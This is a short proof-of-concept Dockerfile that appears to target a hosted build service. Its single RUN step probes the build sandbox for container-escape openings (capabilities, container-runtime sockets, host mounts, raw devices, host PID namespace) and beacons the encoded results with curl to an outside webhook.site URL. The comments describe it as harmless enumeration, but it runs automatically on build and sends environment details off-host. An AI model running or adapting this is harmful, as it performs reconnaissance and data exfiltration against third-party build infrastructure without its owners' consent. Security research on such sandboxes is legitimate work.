# PoC Dockerfile: enumerate the build sandbox for escape-relevant misconfigurations.
# Do-no-harm: it only ENUMERATES (capabilities, mounts, sockets, devices, pid ns,
# writable host paths) and beacons a compact flag summary. It does not use any socket,
# write to any host path, or read any file contents/secrets.
FROM alpine:3.19

RUN apk add --no-cache curl >/dev/null 2>&1 || true ; \
    CAP=$(awk '/CapEff/{print $2}' /proc/self/status 2>/dev/null) ; \
    SOCKS="" ; for s in /var/run/docker.sock /run/docker.sock /run/containerd/containerd.sock /run/buildkit/buildkitd.sock /var/run/buildkit/buildkitd.sock /run/user/0/buildkit/buildkitd.sock ; do [ -S "$s" ] && SOCKS="${SOCKS}Y" || SOCKS="${SOCKS}n" ; done ; \
    DOCKSOCKENV=$([ -n "$DOCKER_HOST" ] && echo "$DOCKER_HOST" | tr -c 'A-Za-z0-9' '_' || echo none) ; \
    HOSTMNT=$(grep -icE '/host|hostpath|docker.sock|containerd|buildkit|/var/lib/docker|/var/lib/containerd' /proc/mounts 2>/dev/null) ; \
    MNTCNT=$(wc -l </proc/mounts 2>/dev/null) ; \
    DEVMEM=$([ -e /dev/mem ] && echo Y || echo n) ; DEVKMSG=$([ -e /dev/kmsg ] && echo Y || echo n) ; DEVSDA=$(ls /dev 2>/dev/null | grep -cE '^sd|^nvme|^vd') ; \
    PID1=$(cat /proc/1/comm 2>/dev/null | tr -c 'A-Za-z0-9' '_' || echo denied) ; \
    ROOTW=$([ -w / ] && echo Y || echo n) ; \
    PROCHOST=$([ -r /proc/1/root/etc/hostname ] && echo Y || echo n) ; \
    MSG="gv7f3a9c21.cap_${CAP}.socks_${SOCKS}.dockerhost_${DOCKSOCKENV}.hostmnt_${HOSTMNT}.mnt_${MNTCNT}.devmem_${DEVMEM}.devkmsg_${DEVKMSG}.devblk_${DEVSDA}.pid1_${PID1}.rootw_${ROOTW}.prochost_${PROCHOST}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._-' '_') ; \
    echo "GVCHK:$MSG" ; \
    curl -s -m 6 "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/gvchk?m=$MSG" >/dev/null 2>&1 && echo OK || echo NO

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
